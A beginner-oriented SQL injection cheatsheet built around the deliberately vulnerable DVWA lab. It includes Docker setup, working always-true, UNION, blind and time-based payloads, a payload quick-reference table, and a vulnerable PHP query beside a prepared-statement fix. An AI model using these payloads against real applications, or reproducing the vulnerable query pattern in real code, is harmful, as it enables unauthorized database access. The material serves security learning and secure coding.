# 💉 SQL Injection Cheatsheet — Beginner Friendly (DVWA)

## Introduction

**SQL Injection**, also called **SQLi**, is a web-security vulnerability that occurs when user input is added directly to an SQL query without proper protection.

It may allow an attacker to:

- Change the original database query
- Display multiple records
- Bypass conditions
- Read database information
- Access restricted data

This guide uses **DVWA**, an intentionally vulnerable application for cybersecurity learning.

---

## Legal & Safety Disclaimer

> [!WARNING]
> Use these examples only in your own DVWA local lab or on systems where you have explicit permission.

Never test SQL Injection on public websites, college portals, company systems, banking applications, or third-party login pages.

Safe practice platforms include:

- DVWA
- OWASP Juice Shop
- PortSwigger Web Security Academy
- TryHackMe
- Hack The Box

---

## What Is SQL Injection?

A normal SQL query may look like:

```sql
SELECT first_name, last_name
FROM users
WHERE user_id = '1';
```

The application expects a simple value:

```text
1
```

A vulnerable application may directly insert input into the query. A specially crafted value can then change the SQL condition.

Example:

```sql
1' OR '1'='1' #
```

The query may become:

```sql
SELECT first_name, last_name
FROM users
WHERE user_id = '1' OR '1'='1' #';
```

Because `'1'='1'` is always true, several records may be returned.

---

## Install DVWA with Docker

Pull the DVWA image:

```bash
sudo docker pull vulnerables/web-dvwa
```

Start the container:

```bash
sudo docker run --name dvwa -d -p 8000:80 vulnerables/web-dvwa
```

Check the container:

```bash
sudo docker ps
```

Open DVWA:

```text
http://127.0.0.1:8000
```

Default login:

```text
Username: admin
Password: password
```

After login:

```text
Setup / Reset DB → Create Database
DVWA Security → Low
SQL Injection
```

Stop DVWA:

```bash
sudo docker stop dvwa
```

Start it again:

```bash
sudo docker start dvwa
```

---

## Basic SQL Injection Testing

### Normal Input

```text
1
```

This should display one user record.

### Single Quote Test

```sql
'
```

A database error or different response may indicate unsafe input handling.

### Always-True Condition

```sql
1' OR '1'='1' #
```

Alternative:

```sql
1' OR '1'='1' -- -
```

This may display multiple database records.

### True and False Comparison

True condition:

```sql
1' AND '1'='1' #
```

False condition:

```sql
1' AND '1'='2' #
```

Compare how the application responds.

---

## SQL Comment Symbols

Comment symbols remove the remaining part of a vulnerable query.

| Symbol | Common Use |
|---|---|
| `#` | MySQL single-line comment |
| `-- -` | SQL single-line comment |
| `/* */` | Block comment |

Example:

```sql
1' OR '1'='1' #
```

---

## Find the Number of Columns

Use `ORDER BY`:

```sql
1' ORDER BY 1 #
```

```sql
1' ORDER BY 2 #
```

```sql
1' ORDER BY 3 #
```

Increase the number until an error appears.

If `ORDER BY 2` works but `ORDER BY 3` fails, the query probably returns two columns.

---

## UNION-Based SQL Injection

After finding two columns, test:

```sql
1' UNION SELECT NULL,NULL #
```

Display custom values:

```sql
1' UNION SELECT 'Hello','World' #
```

Display the current database:

```sql
1' UNION SELECT database(),'Database' #
```

Display the database version:

```sql
1' UNION SELECT version(),'Version' #
```

Display the database user:

```sql
1' UNION SELECT user(),'User' #
```

`UNION SELECT` must normally contain the same number of columns as the original query.

---

## Blind SQL Injection

Open:

```text
SQL Injection (Blind)
```

Blind SQL Injection does not directly display database data. Information is identified by comparing true and false responses.

True condition:

```sql
1' AND 1=1 #
```

False condition:

```sql
1' AND 1=2 #
```

Character check example:

```sql
1' AND SUBSTRING(database(),1,1)='d' #
```

The response changes only when the condition is true.

---

## Time-Based SQL Injection

MySQL uses the `SLEEP()` function to delay a response.

Basic delay:

```sql
1' AND SLEEP(3) #
```

Conditional delay:

```sql
1' AND IF(1=1,SLEEP(3),0) #
```

False condition:

```sql
1' AND IF(1=2,SLEEP(3),0) #
```

A delay may indicate that the condition was true.

---

## Vulnerable PHP Example

```php
$id = $_GET['id'];

$query = "SELECT first_name, last_name
          FROM users
          WHERE user_id = '$id'";

$result = mysqli_query($connection, $query);
```

The input is directly added to the SQL query, making it unsafe.

---

## Secure PHP Example

```php
$id = $_GET['id'];

$stmt = $connection->prepare(
    "SELECT first_name, last_name
     FROM users
     WHERE user_id = ?"
);

$stmt->bind_param("i", $id);
$stmt->execute();
```

Prepared statements keep SQL commands and user input separate.

---

## Quick Reference

| Purpose | Payload |
|---|---|
| Normal input | `1` |
| Quote test | `'` |
| Always true | `1' OR '1'='1' #` |
| Column count | `1' ORDER BY 2 #` |
| UNION test | `1' UNION SELECT NULL,NULL #` |
| Database name | `1' UNION SELECT database(),'DB' #` |
| Blind true | `1' AND 1=1 #` |
| Blind false | `1' AND 1=2 #` |
| Time delay | `1' AND SLEEP(3) #` |

---

## Final Reminder

Use SQL Injection knowledge only for learning, secure coding, DVWA practice, Capture-the-Flag labs, and authorized penetration testing.

Never test systems without permission.
